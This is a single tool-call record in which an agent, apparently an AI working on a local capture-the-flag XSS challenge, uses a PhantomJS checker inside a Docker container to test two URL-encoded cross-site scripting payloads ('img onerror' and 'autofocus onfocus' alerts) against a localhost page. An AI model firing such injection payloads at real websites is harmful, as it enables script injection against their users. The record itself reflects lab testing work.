# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"docker exec -e QT_QPA_PLATFORM=phantom cf46be2ef110 sh -c 'run(){ echo \"== $1\"; echo \"$1\" | timeout 20 phantomjs /python-docker/check.js 2\u003e\u00261 | head -5; }; run \"http://localhost:5000/page?name=%3Cimg+src%3Dx+onerror%3Dalert(%22XSS%22)%3E\"; run \"http://localhost:5000/page?name=%3Cimg+src%3Dx+autofocus+onfocus%3Dalert(%22XSS%22)%3E\"' 2\u003e\u00261 | head -40","timeout":60},"identifier":"verify_xss_phantomjs"}
```

